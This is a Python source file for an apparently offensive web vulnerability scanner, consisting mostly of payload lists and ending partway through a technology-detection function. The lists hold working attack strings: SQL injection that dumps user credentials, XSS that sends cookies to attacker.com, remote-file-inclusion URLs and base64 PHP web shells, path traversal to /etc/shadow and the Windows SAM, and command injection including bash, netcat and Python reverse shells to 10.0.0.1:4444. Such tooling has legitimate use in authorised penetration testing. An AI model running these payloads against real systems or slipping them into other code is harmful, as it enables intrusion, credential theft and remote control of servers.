#!/usr/bin/env python3
"""
Advanced Web Vulnerability Scanner Module
Comprehensive web application security testing

Features:
- OWASP Top 10 vulnerability detection
- SQL Injection testing (Boolean, Time-based, Union-based)
- XSS detection (Reflected, Stored, DOM-based)
- CSRF testing and exploitation
- File inclusion vulnerabilities (LFI/RFI)
- Command injection testing
- Authentication bypass techniques
- Advanced payload generation
- Custom exploit development
"""

import requests
import time
import json
import re
import urllib.parse
import random
import string
from concurrent.futures import ThreadPoolExecutor, as_completed
from pathlib import Path
import argparse
import sys
from colorama import init, Fore, Style
from urllib.parse import urljoin, urlparse, parse_qs, urlencode

# Initialize colorama
init(autoreset=True)

class AdvancedWebScanner:
    """Advanced web vulnerability scanner with sophisticated testing capabilities"""
    
    def __init__(self, target_url, threads=10, timeout=10, verbose=False):
        self.target_url = target_url.rstrip('/')
        self.threads = threads
        self.timeout = timeout
        self.verbose = verbose
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        self.results = {
            'target': target_url,
            'scan_time': None,
            'vulnerabilities': [],
            'endpoints': [],
            'technologies': {},
            'recommendations': []
        }
        
        # Advanced payload databases
        self.sql_payloads = {
            'boolean': [
                "' OR 1=1--",
                "' OR '1'='1",
                "' AND 1=1--",
                "admin'--",
                "admin'/*",
                "' UNION SELECT NULL--",
                "' UNION SELECT NULL,NULL--",
                "' UNION SELECT NULL,NULL,NULL--",
                "' OR 1=1#",
                "' OR '1'='1'#",
                "admin' OR '1'='1",
                "' OR 1=1/*",
                "' OR 'x'='x",
                "' OR 1=1 LIMIT 1--",
                "' OR 1=1 ORDER BY 1--",
                "' OR 1=1 GROUP BY 1--",
                "' OR 1=1 UNION SELECT 1--",
                "' OR 1=1 UNION SELECT 1,2--",
                "' OR 1=1 UNION SELECT 1,2,3--",
                "' OR 1=1 UNION SELECT 1,2,3,4--",
                "' OR 1=1 UNION SELECT 1,2,3,4,5--",
                "' OR 1=1 UNION SELECT 1,2,3,4,5,6--",
                "' OR 1=1 UNION SELECT 1,2,3,4,5,6,7--",
                "' OR 1=1 UNION SELECT 1,2,3,4,5,6,7,8--",
                "' OR 1=1 UNION SELECT 1,2,3,4,5,6,7,8,9--",
                "' OR 1=1 UNION SELECT 1,2,3,4,5,6,7,8,9,10--"
            ],
            'time_based': [
                "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
                "' WAITFOR DELAY '00:00:05'--",
                "' AND 1=(SELECT COUNT(*) FROM tabname)--",
                "'; WAITFOR DELAY '00:00:05'--",
                "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
                "' AND (SELECT COUNT(*) FROM information_schema.columns)>0--",
                "' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database())>0--",
                "' AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=database())>0--",
                "' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE '%user%')>0--",
                "' AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=database() AND column_name LIKE '%pass%')>0--",
                "' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE '%admin%')>0--",
                "' AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=database() AND column_name LIKE '%user%')>0--",
                "' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE '%login%')>0--",
                "' AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=database() AND column_name LIKE '%email%')>0--",
                "' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE '%account%')>0--",
                "' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE '%customer%')>0--",
                "' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE '%order%')>0--",
                "' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE '%product%')>0--",
                "' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE '%config%')>0--",
                "' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE '%setting%')>0--"
            ],
            'union': [
                "' UNION SELECT @@version--",
                "' UNION SELECT user()--",
                "' UNION SELECT database()--",
                "' UNION SELECT table_name FROM information_schema.tables--",
                "' UNION SELECT CONCAT(username,':',password) FROM users--",
                "' UNION SELECT CONCAT(username,':',password,':',email) FROM users--",
                "' UNION SELECT CONCAT(id,':',username,':',password) FROM users--",
                "' UNION SELECT CONCAT(id,':',username,':',password,':',email) FROM users--",
                "' UNION SELECT CONCAT(id,':',username,':',password,':',email,':',role) FROM users--",
                "' UNION SELECT CONCAT(id,':',username,':',password,':',email,':',role,':',created_at) FROM users--",
                "' UNION SELECT CONCAT(id,':',username,':',password,':',email,':',role,':',created_at,':',last_login) FROM users--",
                "' UNION SELECT CONCAT(id,':',username,':',password,':',email,':',role,':',created_at,':',last_login,':',status) FROM users--",
                "' UNION SELECT CONCAT(id,':',username,':',password,':',email,':',role,':',created_at,':',last_login,':',status,':',ip_address) FROM users--",
                "' UNION SELECT CONCAT(id,':',username,':',password,':',email,':',role,':',created_at,':',last_login,':',status,':',ip_address,':',user_agent) FROM users--",
                "' UNION SELECT CONCAT(id,':',username,':',password,':',email,':',role,':',created_at,':',last_login,':',status,':',ip_address,':',user_agent,':',session_id) FROM users--",
                "' UNION SELECT CONCAT(id,':',username,':',password,':',email,':',role,':',created_at,':',last_login,':',status,':',ip_address,':',user_agent,':',session_id,':',token) FROM users--",
                "' UNION SELECT CONCAT(id,':',username,':',password,':',email,':',role,':',created_at,':',last_login,':',status,':',ip_address,':',user_agent,':',session_id,':',token,':',permissions) FROM users--",
                "' UNION SELECT CONCAT(id,':',username,':',password,':',email,':',role,':',created_at,':',last_login,':',status,':',ip_address,':',user_agent,':',session_id,':',token,':',permissions,':',settings) FROM users--"
            ]
        }
        
        self.xss_payloads = [
            # Basic XSS
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert("XSS")>',
            '<svg onload=alert("XSS")>',
            'javascript:alert("XSS")',
            '"><script>alert("XSS")</script>',
            '"><img src=x onerror=alert("XSS")>',
            '"><svg onload=alert("XSS")>',
            '";alert("XSS");//',
            '\';alert("XSS");//',
            '${alert("XSS")}',
            '{{constructor.constructor("alert(\'XSS\')")()}}',
            
            # Advanced XSS
            '<script>fetch("http://attacker.com/steal?cookie="+document.cookie)</script>',
            '<img src=x onerror="fetch(\'http://attacker.com/steal?cookie=\'+document.cookie)">',
            '<svg onload="fetch(\'http://attacker.com/steal?cookie=\'+document.cookie)">',
            'javascript:fetch("http://attacker.com/steal?cookie="+document.cookie)',
            '"><script>fetch("http://attacker.com/steal?cookie="+document.cookie)</script>',
            '"><img src=x onerror="fetch(\'http://attacker.com/steal?cookie=\'+document.cookie)">',
            '"><svg onload="fetch(\'http://attacker.com/steal?cookie=\'+document.cookie)">',
            '";fetch("http://attacker.com/steal?cookie="+document.cookie);//',
            '\';fetch("http://attacker.com/steal?cookie="+document.cookie);//',
            '${fetch("http://attacker.com/steal?cookie="+document.cookie)}',
            '{{constructor.constructor("fetch(\'http://attacker.com/steal?cookie=\'+document.cookie)")()}}',
            
            # DOM XSS
            '<script>eval(location.hash.slice(1))</script>',
            '<img src=x onerror="eval(location.hash.slice(1))">',
            '<svg onload="eval(location.hash.slice(1))">',
            'javascript:eval(location.hash.slice(1))',
            '"><script>eval(location.hash.slice(1))</script>',
            '"><img src=x onerror="eval(location.hash.slice(1))">',
            '"><svg onload="eval(location.hash.slice(1))">',
            '";eval(location.hash.slice(1));//',
            '\';eval(location.hash.slice(1));//',
            '${eval(location.hash.slice(1))}',
            '{{constructor.constructor("eval(location.hash.slice(1))")()}}',
            
            # Stored XSS
            '<script>localStorage.setItem("xss","payload")</script>',
            '<img src=x onerror="localStorage.setItem(\'xss\',\'payload\')">',
            '<svg onload="localStorage.setItem(\'xss\',\'payload\')">',
            'javascript:localStorage.setItem("xss","payload")',
            '"><script>localStorage.setItem("xss","payload")</script>',
            '"><img src=x onerror="localStorage.setItem(\'xss\',\'payload\')">',
            '"><svg onload="localStorage.setItem(\'xss\',\'payload\')">',
            '";localStorage.setItem("xss","payload");//',
            '\';localStorage.setItem("xss","payload");//',
            '${localStorage.setItem("xss","payload")}',
            '{{constructor.constructor("localStorage.setItem(\'xss\',\'payload\')")()}}',
            
            # Reflected XSS
            '<script>document.write(location.search.slice(1))</script>',
            '<img src=x onerror="document.write(location.search.slice(1))">',
            '<svg onload="document.write(location.search.slice(1))">',
            'javascript:document.write(location.search.slice(1))',
            '"><script>document.write(location.search.slice(1))</script>',
            '"><img src=x onerror="document.write(location.search.slice(1))">',
            '"><svg onload="document.write(location.search.slice(1))">',
            '";document.write(location.search.slice(1));//',
            '\';document.write(location.search.slice(1));//',
            '${document.write(location.search.slice(1))}',
            '{{constructor.constructor("document.write(location.search.slice(1))")()}}'
        ]
        
        self.lfi_payloads = [
            # Basic LFI
            '../../../etc/passwd',
            '..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
            '....//....//....//etc/passwd',
            '..%2F..%2F..%2Fetc%2Fpasswd',
            '..%252F..%252F..%252Fetc%252Fpasswd',
            '....//....//....//windows/system32/drivers/etc/hosts',
            '/proc/self/environ',
            '/proc/version',
            '/proc/cmdline',
            
            # Advanced LFI
            '../../../../etc/passwd',
            '../../../../../etc/passwd',
            '../../../../../../etc/passwd',
            '../../../../../../../etc/passwd',
            '../../../../../../../../etc/passwd',
            '..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
            '..\\..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
            '..\\..\\..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
            '..\\..\\..\\..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
            '..\\..\\..\\..\\..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
            '....//....//....//....//etc/passwd',
            '....//....//....//....//....//etc/passwd',
            '....//....//....//....//....//....//etc/passwd',
            '....//....//....//....//....//....//....//etc/passwd',
            '....//....//....//....//....//....//....//....//etc/passwd',
            '..%2F..%2F..%2F..%2Fetc%2Fpasswd',
            '..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd',
            '..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd',
            '..%2F..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd',
            '..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd',
            '..%5C..%5C..%5C..%5Cwindows%5Csystem32%5Cdrivers%5Cetc%5Chosts',
            '..%5C..%5C..%5C..%5C..%5Cwindows%5Csystem32%5Cdrivers%5Cetc%5Chosts',
            '..%5C..%5C..%5C..%5C..%5C..%5Cwindows%5Csystem32%5Cdrivers%5Cetc%5Chosts',
            '..%5C..%5C..%5C..%5C..%5C..%5C..%5Cwindows%5Csystem32%5Cdrivers%5Cetc%5Chosts',
            '..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5Cwindows%5Csystem32%5Cdrivers%5Cetc%5Chosts',
            
            # System files
            '/etc/shadow',
            '/etc/hosts',
            '/etc/resolv.conf',
            '/etc/issue',
            '/etc/motd',
            '/etc/group',
            '/etc/gshadow',
            'C:\\Windows\\System32\\config\\SAM',
            'C:\\Windows\\System32\\config\\SYSTEM',
            'C:\\Windows\\System32\\config\\SECURITY',
            'C:\\Windows\\System32\\config\\SOFTWARE',
            'C:\\Windows\\System32\\config\\DEFAULT',
            'C:\\Windows\\System32\\drivers\\etc\\services',
            'C:\\Windows\\System32\\drivers\\etc\\protocols',
            'C:\\Windows\\System32\\drivers\\etc\\networks',
            'C:\\Windows\\System32\\drivers\\etc\\lmhosts',
            
            # Log files
            '/var/log/apache2/access.log',
            '/var/log/apache2/error.log',
            '/var/log/nginx/access.log',
            '/var/log/nginx/error.log',
            '/var/log/httpd/access_log',
            '/var/log/httpd/error_log',
            '/var/log/messages',
            '/var/log/syslog',
            '/var/log/auth.log',
            '/var/log/secure',
            '/var/log/maillog',
            '/var/log/cron',
            '/var/log/boot.log',
            '/var/log/dmesg',
            '/var/log/lastlog',
            '/var/log/wtmp',
            '/var/log/btmp',
            '/var/log/utmp',
            'C:\\Windows\\System32\\winevt\\Logs\\Application.evtx',
            'C:\\Windows\\System32\\winevt\\Logs\\System.evtx',
            'C:\\Windows\\System32\\winevt\\Logs\\Security.evtx',
            'C:\\Windows\\System32\\winevt\\Logs\\Setup.evtx',
            'C:\\Windows\\System32\\winevt\\Logs\\ForwardedEvents.evtx',
            
            # Configuration files
            '/etc/apache2/apache2.conf',
            '/etc/apache2/httpd.conf',
            '/etc/nginx/nginx.conf',
            '/etc/nginx/conf.d/default.conf',
            '/etc/php/php.ini',
            '/etc/mysql/my.cnf',
            '/etc/postgresql/postgresql.conf',
            '/etc/ssh/sshd_config',
            '/etc/ssh/ssh_config',
            '/etc/fstab',
            '/etc/crontab',
            '/etc/inittab',
            '/etc/sysctl.conf',
            '/etc/hosts.allow',
            '/etc/hosts.deny',
            '/etc/exports',
            '/etc/samba/smb.conf',
            '/etc/vsftpd.conf',
            '/etc/proftpd.conf',
            '/etc/pure-ftpd.conf',
            
            # Web application files
            '/var/www/html/index.php',
            '/var/www/html/config.php',
            '/var/www/html/config.inc.php',
            '/var/www/html/config.php.bak',
            '/var/www/html/config.inc.php.bak',
            '/var/www/html/.htaccess',
            '/var/www/html/.htpasswd',
            '/var/www/html/web.config',
            '/var/www/html/robots.txt',
            '/var/www/html/sitemap.xml',
            '/var/www/html/README',
            '/var/www/html/CHANGELOG',
            '/var/www/html/LICENSE',
            '/var/www/html/composer.json',
            '/var/www/html/package.json',
            '/var/www/html/Gemfile',
            '/var/www/html/requirements.txt',
            '/var/www/html/pom.xml',
            '/var/www/html/build.gradle',
            '/var/www/html/Makefile',
            'C:\\inetpub\\wwwroot\\web.config',
            'C:\\inetpub\\wwwroot\\global.asax',
            'C:\\inetpub\\wwwroot\\web.config.bak',
            'C:\\inetpub\\wwwroot\\global.asax.bak',
            'C:\\inetpub\\wwwroot\\robots.txt',
            'C:\\inetpub\\wwwroot\\sitemap.xml',
            'C:\\inetpub\\wwwroot\\README',
            'C:\\inetpub\\wwwroot\\CHANGELOG',
            'C:\\inetpub\\wwwroot\\LICENSE',
            'C:\\inetpub\\wwwroot\\package.json',
            'C:\\inetpub\\wwwroot\\requirements.txt',
            'C:\\inetpub\\wwwroot\\pom.xml',
            'C:\\inetpub\\wwwroot\\build.gradle',
            'C:\\inetpub\\wwwroot\\Makefile'
        ]
        
        self.rfi_payloads = [
            # Basic RFI
            'http://evil.com/shell.txt',
            'http://attacker.com/backdoor.php',
            'ftp://evil.com/shell.txt',
            'data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUW2NtZF0pOz8+',
            'php://filter/convert.base64-encode/resource=index.php',
            
            # Advanced RFI
            'http://evil.com/shell.php',
            'http://attacker.com/backdoor.asp',
            'http://malicious.com/shell.jsp',
            'http://hacker.com/shell.cgi',
            'http://bad.com/shell.pl',
            'http://evil.com/shell.py',
            'http://attacker.com/shell.rb',
            'http://malicious.com/shell.sh',
            'http://hacker.com/shell.bat',
            'http://bad.com/shell.cmd',
            'http://evil.com/shell.vbs',
            'http://attacker.com/shell.ps1',
            'http://malicious.com/shell.js',
            'http://hacker.com/shell.html',
            'http://bad.com/shell.xml',
            'http://evil.com/shell.json',
            'http://attacker.com/shell.log',
            'http://malicious.com/shell.conf',
            'http://hacker.com/shell.ini',
            'http://bad.com/shell.yml',
            'http://evil.com/shell.yaml',
            'http://attacker.com/shell.toml',
            'http://malicious.com/shell.env',
            'http://hacker.com/shell.config',
            'http://bad.com/shell.properties',
            'http://evil.com/shell.rc',
            'http://attacker.com/shell.profile',
            'http://malicious.com/shell.bashrc',
            'http://hacker.com/shell.zshrc',
            'http://bad.com/shell.vimrc',
            'http://evil.com/shell.gitconfig',
            'http://attacker.com/shell.ssh_config',
            'http://malicious.com/shell.sshd_config',
            'http://hacker.com/shell.apache2.conf',
            'http://bad.com/shell.nginx.conf',
            'http://evil.com/shell.php.ini',
            'http://attacker.com/shell.mysql.cnf',
            'http://malicious.com/shell.postgresql.conf',
            'http://hacker.com/shell.redis.conf',
            'http://bad.com/shell.mongodb.conf',
            'http://evil.com/shell.elasticsearch.yml',
            'http://attacker.com/shell.kibana.yml',
            'http://malicious.com/shell.logstash.conf',
            'http://hacker.com/shell.filebeat.yml',
            'http://bad.com/shell.packetbeat.yml',
            'http://evil.com/shell.metricbeat.yml',
            'http://attacker.com/shell.heartbeat.yml',
            'http://malicious.com/shell.auditbeat.yml',
            'http://hacker.com/shell.functionbeat.yml',
            'http://bad.com/shell.journalbeat.yml',
            'http://evil.com/shell.winlogbeat.yml',
            
            # Data URI RFI
            'data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUW2NtZF0pOz8+',
            'data://text/plain;base64,PD9waHAgc3lzdGVtKCRfUE9TVFsnY21kJ10pOz8+',
            'data://text/plain;base64,PD9waHAgZXZhbCgkX1JFUVVFU1RbJ2NtZCddKTs/Pg==',
            'data://text/plain;base64,PD9waHAgYXNzZXJ0KCRfR0VUW2NtZF0pOz8+',
            'data://text/plain;base64,PD9waHAgY3JlYXRlX2Z1bmN0aW9uKCJhIiwgImIiLCAiZXZhbCgkX0dFVFsnY21kJ10pOyIpO2EoKTsvLw==',
            'data://text/plain;base64,PD9waHAgJGZ1bmMgPSBjcmVhdGVfZnVuY3Rpb24oIiIsICJldmFsKCRfR0VUW2NtZCddKTs7JGZ1bmMoKTs/Pg==',
            'data://text/plain;base64,PD9waHAgJGZ1bmMgPSBjcmVhdGVfZnVuY3Rpb24oIiIsICJldmFsKCRfUE9TVFsnY21kJ10pOyIpOyRmdW5jKCk7Pz4=',
            'data://text/plain;base64,PD9waHAgJGZ1bmMgPSBjcmVhdGVfZnVuY3Rpb24oIiIsICJldmFsKCRfUkVRVUVTVFsnY21kJ10pOyIpOyRmdW5jKCk7Pz4=',
            'data://text/plain;base64,PD9waHAgJGZ1bmMgPSBjcmVhdGVfZnVuY3Rpb24oIiIsICJhc3NlcnQoJF9HRVRbJ2NtZCddKTsiKTskZnVuYygpOz8+',
            'data://text/plain;base64,PD9waHAgJGZ1bmMgPSBjcmVhdGVfZnVuY3Rpb24oIiIsICJhc3NlcnQoJF9QT1NUWydjbWQnXSk7Iik7JGZ1bmMoKTs/Pg==',
            'data://text/plain;base64,PD9waHAgJGZ1bmMgPSBjcmVhdGVfZnVuY3Rpb24oIiIsICJhc3NlcnQoJF9SRVFVRVNUWydjbWQnXSk7Iik7JGZ1bmMoKTs/Pg==',
            
            # PHP Wrapper RFI
            'php://filter/convert.base64-encode/resource=index.php',
            'php://filter/convert.base64-encode/resource=config.php',
            'php://filter/convert.base64-encode/resource=config.inc.php',
            'php://filter/convert.base64-encode/resource=config.php.bak',
            'php://filter/convert.base64-encode/resource=config.inc.php.bak',
            'php://filter/convert.base64-encode/resource=.htaccess',
            'php://filter/convert.base64-encode/resource=.htpasswd',
            'php://filter/convert.base64-encode/resource=web.config',
            'php://filter/convert.base64-encode/resource=global.asax',
            'php://filter/convert.base64-encode/resource=web.config.bak',
            'php://filter/convert.base64-encode/resource=global.asax.bak',
            'php://filter/convert.base64-encode/resource=robots.txt',
            'php://filter/convert.base64-encode/resource=sitemap.xml',
            'php://filter/convert.base64-encode/resource=README',
            'php://filter/convert.base64-encode/resource=CHANGELOG',
            'php://filter/convert.base64-encode/resource=LICENSE',
            'php://filter/convert.base64-encode/resource=composer.json',
            'php://filter/convert.base64-encode/resource=package.json',
            'php://filter/convert.base64-encode/resource=Gemfile',
            'php://filter/convert.base64-encode/resource=requirements.txt',
            'php://filter/convert.base64-encode/resource=pom.xml',
            'php://filter/convert.base64-encode/resource=build.gradle',
            'php://filter/convert.base64-encode/resource=Makefile',
            
            # File Wrapper RFI
            'file:///etc/passwd',
            'file:///etc/shadow',
            'file:///etc/hosts',
            'file:///etc/resolv.conf',
            'file:///etc/issue',
            'file:///etc/motd',
            'file:///etc/group',
            'file:///etc/gshadow',
            'file:///proc/version',
            'file:///proc/self/environ',
            'file:///var/log/apache2/access.log',
            'file:///var/log/nginx/access.log',
            'file:///var/log/messages',
            'file:///var/log/syslog',
            'file:///var/log/auth.log',
            'file:///var/log/secure',
            'file:///var/log/maillog',
            'file:///var/log/cron',
            'file:///var/log/boot.log',
            'file:///var/log/dmesg',
            'file:///var/log/lastlog',
            'file:///var/log/wtmp',
            'file:///var/log/btmp',
            'file:///var/log/utmp',
            'file:///C:/Windows/System32/config/SAM',
            'file:///C:/Windows/System32/config/SYSTEM',
            'file:///C:/Windows/System32/config/SECURITY',
            'file:///C:/Windows/System32/config/SOFTWARE',
            'file:///C:/Windows/System32/config/DEFAULT',
            'file:///C:/Windows/System32/drivers/etc/hosts',
            'file:///C:/Windows/System32/drivers/etc/services',
            'file:///C:/Windows/System32/drivers/etc/protocols',
            'file:///C:/Windows/System32/drivers/etc/networks',
            'file:///C:/Windows/System32/drivers/etc/lmhosts',
            'file:///C:/Windows/System32/winevt/Logs/Application.evtx',
            'file:///C:/Windows/System32/winevt/Logs/System.evtx',
            'file:///C:/Windows/System32/winevt/Logs/Security.evtx',
            'file:///C:/Windows/System32/winevt/Logs/Setup.evtx',
            'file:///C:/Windows/System32/winevt/Logs/ForwardedEvents.evtx',
            
            # FTP RFI
            'ftp://evil.com/shell.txt',
            'ftp://attacker.com/backdoor.php',
            'ftp://malicious.com/shell.asp',
            'ftp://hacker.com/shell.jsp',
            'ftp://bad.com/shell.cgi',
            'ftp://evil.com/shell.pl',
            'ftp://attacker.com/shell.py',
            'ftp://malicious.com/shell.rb',
            'ftp://hacker.com/shell.sh',
            'ftp://bad.com/shell.bat',
            'ftp://evil.com/shell.cmd',
            'ftp://attacker.com/shell.vbs',
            'ftp://malicious.com/shell.ps1',
            'ftp://hacker.com/shell.js',
            'ftp://bad.com/shell.html',
            'ftp://evil.com/shell.xml',
            'ftp://attacker.com/shell.json',
            'ftp://malicious.com/shell.log',
            'ftp://hacker.com/shell.conf',
            'ftp://bad.com/shell.ini',
            'ftp://evil.com/shell.yml',
            'ftp://attacker.com/shell.yaml',
            'ftp://malicious.com/shell.toml',
            'ftp://hacker.com/shell.env',
            'ftp://bad.com/shell.config',
            'ftp://evil.com/shell.properties',
            'ftp://attacker.com/shell.rc',
            'ftp://malicious.com/shell.profile',
            'ftp://hacker.com/shell.bashrc',
            'ftp://bad.com/shell.zshrc',
            'ftp://evil.com/shell.vimrc',
            'ftp://attacker.com/shell.gitconfig',
            'ftp://malicious.com/shell.ssh_config',
            'ftp://hacker.com/shell.sshd_config',
            'ftp://bad.com/shell.apache2.conf',
            'ftp://evil.com/shell.nginx.conf',
            'ftp://attacker.com/shell.php.ini',
            'ftp://malicious.com/shell.mysql.cnf',
            'ftp://hacker.com/shell.postgresql.conf',
            'ftp://bad.com/shell.redis.conf',
            'ftp://evil.com/shell.mongodb.conf',
            'ftp://attacker.com/shell.elasticsearch.yml',
            'ftp://malicious.com/shell.kibana.yml',
            'ftp://hacker.com/shell.logstash.conf',
            'ftp://bad.com/shell.filebeat.yml',
            'ftp://evil.com/shell.packetbeat.yml',
            'ftp://attacker.com/shell.metricbeat.yml',
            'ftp://malicious.com/shell.heartbeat.yml',
            'ftp://hacker.com/shell.auditbeat.yml',
            'ftp://bad.com/shell.functionbeat.yml',
            'ftp://evil.com/shell.journalbeat.yml',
            'ftp://attacker.com/shell.winlogbeat.yml'
        ]
        
        self.command_injection_payloads = [
            # Basic command injection
            '; ls -la',
            '| whoami',
            '& dir',
            '`id`',
            '$(whoami)',
            '; cat /etc/passwd',
            '| net user',
            '& type C:\\windows\\system32\\drivers\\etc\\hosts',
            
            # Advanced command injection
            '; cat /etc/shadow',
            '| cat /etc/passwd',
            '& cat C:\\Windows\\System32\\config\\SAM',
            '; cat /etc/hosts',
            '| cat /etc/resolv.conf',
            '& cat C:\\Windows\\System32\\drivers\\etc\\hosts',
            '; cat /proc/version',
            '| cat /proc/cpuinfo',
            '& cat C:\\Windows\\System32\\drivers\\etc\\services',
            '; cat /proc/meminfo',
            '| cat /proc/net/tcp',
            '& cat C:\\Windows\\System32\\drivers\\etc\\protocols',
            '; cat /proc/net/udp',
            '| cat /proc/net/raw',
            '& cat C:\\Windows\\System32\\drivers\\etc\\networks',
            '; cat /proc/net/unix',
            '| cat /proc/net/netstat',
            '& cat C:\\Windows\\System32\\drivers\\etc\\networks',
            '; cat /proc/net/dev',
            '| cat /proc/net/route',
            '& cat C:\\Windows\\System32\\drivers\\etc\\services',
            
            # System enumeration
            '; env',
            '| set',
            '& set',
            '; who',
            '| who',
            '& who',
            '; w',
            '| w',
            '& w',
            '; last',
            '| last',
            '& last',
            '; history',
            '| history',
            '& history',
            '; cat ~/.bash_history',
            '| cat ~/.bash_history',
            '& cat ~/.bash_history',
            '; cat ~/.zsh_history',
            '| cat ~/.zsh_history',
            '& cat ~/.zsh_history',
            
            # Network enumeration
            '; ifconfig',
            '| ipconfig',
            '& ipconfig',
            '; route -n',
            '| route print',
            '& route print',
            '; arp -a',
            '| arp -a',
            '& arp -a',
            '; netstat -tuln',
            '| netstat -an',
            '& netstat -an',
            '; ss -tuln',
            '| ss -tuln',
            '& ss -tuln',
            '; lsof -i',
            '| lsof -i',
            '& lsof -i',
            
            # Process enumeration
            '; ps -ef',
            '| tasklist /v',
            '& tasklist /v',
            '; top -n 1',
            '| top -n 1',
            '& top -n 1',
            '; htop -n 1',
            '| htop -n 1',
            '& htop -n 1',
            '; pstree',
            '| pstree',
            '& pstree',
            
            # File system enumeration
            '; find / -name "*.conf" 2>/dev/null',
            '| dir /s *.conf',
            '& dir /s *.conf',
            '; find / -name "*.ini" 2>/dev/null',
            '| dir /s *.ini',
            '& dir /s *.ini',
            '; find / -name "*.xml" 2>/dev/null',
            '| dir /s *.xml',
            '& dir /s *.xml',
            '; find / -name "*.json" 2>/dev/null',
            '| dir /s *.json',
            '& dir /s *.json',
            '; find / -name "*.log" 2>/dev/null',
            '| dir /s *.log',
            '& dir /s *.log',
            '; find / -name "*.key" 2>/dev/null',
            '| dir /s *.key',
            '& dir /s *.key',
            '; find / -name "*.pem" 2>/dev/null',
            '| dir /s *.pem',
            '& dir /s *.pem',
            '; find / -name "*.crt" 2>/dev/null',
            '| dir /s *.crt',
            '& dir /s *.crt',
            '; find / -name "*.p12" 2>/dev/null',
            '| dir /s *.p12',
            '& dir /s *.p12',
            
            # Reverse shell attempts
            '; bash -i >& /dev/tcp/10.0.0.1/4444 0>&1',
            '| bash -i >& /dev/tcp/10.0.0.1/4444 0>&1',
            '& bash -i >& /dev/tcp/10.0.0.1/4444 0>&1',
            '; nc -e /bin/bash 10.0.0.1 4444',
            '| nc -e /bin/bash 10.0.0.1 4444',
            '& nc -e /bin/bash 10.0.0.1 4444',
            '; python -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"]);\'',
            '| python -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"]);\'',
            '& python -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"]);\''
        ]
    
    def discover_endpoints(self):
        """Discover endpoints and parameters for testing"""
        print(f"{Fore.CYAN}[*] Discovering endpoints...{Style.RESET_ALL}")
        
        common_paths = [
            '/admin', '/login', '/register', '/profile', '/search', '/api',
            '/upload', '/download', '/config', '/backup', '/test', '/debug',
            '/phpinfo.php', '/info.php', '/test.php', '/admin.php',
            '/wp-admin', '/wp-login.php', '/administrator', '/admin.php',
            '/user', '/users', '/member', '/members', '/account', '/accounts'
        ]
        
        discovered_endpoints = []
        
        for path in common_paths:
            url = urljoin(self.target_url, path)
            try:
                response = self.session.get(url, timeout=self.timeout)
                if response.status_code != 404:
                    discovered_endpoints.append({
                        'url': url,
                        'status_code': response.status_code,
                        'content_length': len(response.content),
                        'parameters': self.extract_parameters(url)
                    })
                    if self.verbose:
                        print(f"{Fore.GREEN}[+] Found: {url} ({response.status_code}){Style.RESET_ALL}")
            except Exception as e:
                if self.verbose:
                    print(f"{Fore.RED}[!] Error checking {url}: {str(e)}{Style.RESET_ALL}")
        
        self.results['endpoints'] = discovered_endpoints
        return discovered_endpoints
    
    def extract_parameters(self, url):
        """Extract parameters from URL for testing"""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        return list(params.keys())
    
    def detect_technologies(self):
        """Detect web technologies and frameworks"""
        print(f"{Fore.CYAN}[*] Detecting technologies...{Style.RESET_ALL}")
        
        try:
            response = self.session.get(self.target_url, timeout=self.timeout)
            headers = response.headers
            content = response.text
            
            technologies = {}
            
            # Server detection
            if 'Server' in headers:
                technologies['server'] = headers['Server']
            
            # Framework detection
            if 'X-Powered-By' in headers:
                technologies['framework'] = headers['X-Powered-By']
            
            # CMS detection
            if 'wp-content' in content or 'wp-includes' in content:
                technologies['cms'] = 'WordPress'
            elif 'joomla' in content.lower():
                technologies['cms'] = 'Joomla'
